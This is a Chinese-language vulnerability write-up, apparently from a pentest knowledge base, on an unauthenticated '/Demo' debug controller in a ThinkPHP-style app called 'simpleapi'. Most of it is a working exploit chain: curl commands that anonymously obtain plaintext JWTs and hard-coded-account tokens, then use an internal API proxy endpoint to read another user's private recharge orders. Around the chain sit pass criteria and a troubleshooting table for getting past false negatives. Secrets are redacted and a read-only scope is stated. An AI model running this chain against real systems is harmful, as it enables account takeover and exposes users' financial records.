# simpleapi /Demo 调试控制器零鉴权 → 明文 JWT → 账号接管（vuln_class: auth-validate control / unauthorized）

> 本条的独特性：同主机另有 mm_stat 应用的同名 `/Demo` 控制器（kb 805、737），但那套响应是 AES 信封、必须先用同站 file:// 读源码拿 key/iv 才能解密。
> **simpleapi（vhost 独立、root=/home/simpleapi/public）的 `/Demo/*` 直接返回明文 JSON**，token 肉眼可见，三个请求即可闭环，不需要任何源码读取或解密步骤。

## 0. 原理

- simpleapi 是 ThinkPHP 6 风格自研应用，`app/middleware.php` 返回空数组（无全局鉴权），路由自动绑定 `GET /<Controller>/<method>`。
- `app/controller/Demo.php` 是遗留的「业务接口调试壳」，所有方法无鉴权。其中：
  - `userdetail()`：服务端按固定/半固定参数调内部会员 API，把用户资料与**现场新签发的 HS256 JWT** 原样明文回吐；
  - `login()`：用源码里**硬编码的账号口令**登录内部 API，回吐另一账号资料与新 token；
  - `connect($url,$passData)`：`public` 且接受任意路径，充当内部 API 代理。
- 结果：匿名者拿到有效会员 JWT，经 `connect` 以该用户身份读取账单等私有数据 → 账号接管。

## 1. 前置条件

1. 目标 80 可达。
2. **Host 必须是绑定该应用的 vhost**（本例 root 指向 `/home/simpleapi/public`）。同机可能还有别的应用/vhost（如 `/home/mm_stat`），Host 不对会被别的应用接管、得到完全不同的响应（甚至 AES 密文，别误判成本条失败）。
3. 无需账号 / Cookie / Token / 签名 / CSRF。
4. 本机有系统代理时加 `--noproxy '*'`，否则可能落到代理/CDN 首页 → 假阴性。

## 2. 复现步骤

### 2.1 阴性对照（先证明路由真实存在，不是「什么都回 200」）

```bash
T=http://<IP>; VH=<该应用绑定 vhost>
curl -sS --noproxy '*' -o - -w '\n[%{http_code}]\n' -H "Host: $VH" "$T/Demo/zzz"
# 期望 404 + <h1>方法不存在:app\controller\Demo->zzz()</h1>
```

### 2.2 匿名取用户资料 + 即签 JWT（明文，无加密）

```bash
curl -sS --noproxy '*' -H "Host: $VH" "$T/Demo/userdetail"
```

期望 `200`，正文形如（已脱敏）：

```json
{"data":{"id":<UID>,"username":"<REDACTED:PHONE>","status":"1","vip_level":"1",
         "phone_code":"+60","points":"0", ...,
         "timestamp":<TS>,"token":"<REDACTED:JWT>"}}
```

判据关键：`token` 是 JWT 三段式，payload 解开为：

```json
{"id":<UID>,"created_at":<TS>}
```

`created_at` ≈ 本次请求时刻（每次刷新）→ **服务端为匿名请求即时签发**，不是静态常量。

### 2.3 匿名触发服务端代登录（换另一账号 token）

```bash
curl -sS --noproxy '*' -H "Host: $VH" "$T/Demo/login"
```

期望 `200`，明文返回另一账号的 `id` / `username` / `phone` / `token`，`created_at` 同样为当前时刻。
意义：说明「硬编码账号随手可取、token 可反复签发」，且不受上一步那个 uid 限制。

### 2.4 用 token 打 connect 代理读私有账单（闭环）

```bash
TOK=<2.2 或 2.3 拿到的 JWT>
curl -sS --noproxy '*' -G -H "Host: $VH" "$T/Demo/connect" \
  --data-urlencode "url=user/bill" \
  --data-urlencode "passData[token]=$TOK"
```

期望 `200`，`data` 为按月分组的真实充值订单：

```json
{"data":[{"month":"2022-11","list":[
  {"id":<OID>,"order_id":"<...>","amount":"1200.00","user_id":<UID>,"goods_type":"topup", ...},
  {"id":<OID>,"order_id":"<...>","amount":"100.00","user_id":<UID>, ...}
]}]}
```

判据：订单 `user_id` 与 token 内 `id` 一致、金额/订单号为真实业务量级 → 账号接管成立。

## 3. 判据汇总

1. `/Demo/zzz` → 404「方法不存在」，而 `/Demo/userdetail` → 200 明文 JSON；
2. 返回的 `token` 三段 JWT，payload `{"id":..,"created_at":<now>}`，**created_at 为请求时刻**；
3. 该 token 经 `/Demo/connect?url=user/bill` 返回非空订单，而不是鉴权失败；
4. 订单 `user_id` 与 JWT `id` 对应。

## 4. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回站点首页 HTML / SPA 外壳 | 本机系统代理劫持 → 加 `--noproxy '*'` 直连 IP |
| 404 或「方法不存在」 | 这台 vhost 的应用里 Demo 路由已下线；确认 root 指向的是 `/home/<app>/public` 且 `app/controller/Demo.php` 存在 |
| 返回 `{"code":0,"data":"<base64>","suffix":"..."}` | 你打到了**同机另一套应用**（mm_stat），那套是 AES 信封 → 见 kb 805；换回本应用正确 Host |
| 200 但 `data` 为空/`code` 非 0 | 内部会员 API 不可达或硬编码账号已改（源码里看内部基址是否可达） |
| token 打 user/bill 返回鉴权失败/空 | token 取错应用（不同 vhost 的 JWT 不通用）或 `created_at` 太老已过期（重取一枚） |
| 明文里看着像乱码 | 不是本条应用；本条就是明文 JSON，无 AES |

## 5. 边界与已证否

- **只读**：拉到一条订单证明闭环即停，不要整表导出、不要调写接口。
- 硬编码账号口令属于应用自身凭据，**不做在线口令喷洒/强度验证**；其价值是「服务端已自动使用」这一事实。
- `/Demo/userdetail` 返回的是控制器固定/半固定参数对应的账号，**不是任意 uid 枚举**；扩面应走「换 token + connect 代理」，不要拼 uid 撞库。
- 不同 vhost 的 token 不能互用（同主机多应用各自签发/校验）。

## 6. 与同主机既有条目的区别（避免重复劳动）

| 条目 | 应用/vhost | 入口 | 响应形态 |
|---|---|---|---|
| 本条 | simpleapi（/home/simpleapi/public） | `/Demo/userdetail`、`/Demo/login`、`/Demo/connect` | **明文 JSON**，无需解密 |
| kb 805 | mm_stat | `/Demo/login`、`/Demo/userdetail`、`/Demo/bill`、`/Demo/curlPost` | AES-256-CBC 信封，需源码 key/iv |
| kb 737 | mm_stat | `/demo/user` | Xdebug var_export，直出 token + sign_key |
| kb 700 | mm_stat | `/demo/connect?url=config/base` | 通用内网 API 代理 |
| kb 838 | simpleapi | `/Data/*`、`/Report/*` | 明文业务统计 |

## 7. 脱敏说明

账号名、手机号、JWT、硬编码口令均以 `<REDACTED:*>` / `<...>` 占位，复现时由目标自身响应给出；正文已剔除客户名与无关资产名，仅保留 IP/vhost 占位。
